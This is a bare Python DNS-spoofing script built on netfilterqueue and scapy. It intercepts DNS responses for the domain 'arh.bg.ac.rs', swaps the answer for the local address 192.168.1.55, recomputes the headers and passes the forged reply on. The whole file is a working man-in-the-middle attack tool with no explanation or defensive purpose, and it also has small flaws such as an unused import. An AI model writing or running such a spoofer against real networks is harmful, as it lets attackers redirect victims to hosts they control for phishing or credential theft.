#!/usr/bin/python

import netfilterqueue
import scapy.all as scapy
from scapy.tools.UTscapy import scapy_path

def del_fields(packet):
    del packet[scapy.IP].len
    del packet[scapy.IP].chksum
    del packet[scapy.UDP].len
    del packet[scapy.UDP].chksum

    return packet

def process_packet(packet):
    scapy_packet = scapy.IP(packet.get_payload())
    if scapy_packet.haslayer(scapy.DNSRR):
        qname = scapy_packet[scapy.DNSQR].qname
        if"arh.bg.ac.rs" in qname:
            answer = scapy.DNSRR(rrname=qname, rdata="192.168.1.55")
            scapy_packet[scapy.DNS].an = answer
            scapy_packet[scapy.DNS].ancount = 1

            scapy_packet= del_fields(scapy_packet)

            packet.set_payload(scapy_packet)
    packet.accept()


queue = netfilterqueue.NetfilterQueue()
queue.bind(0, process_packet)
queue.run()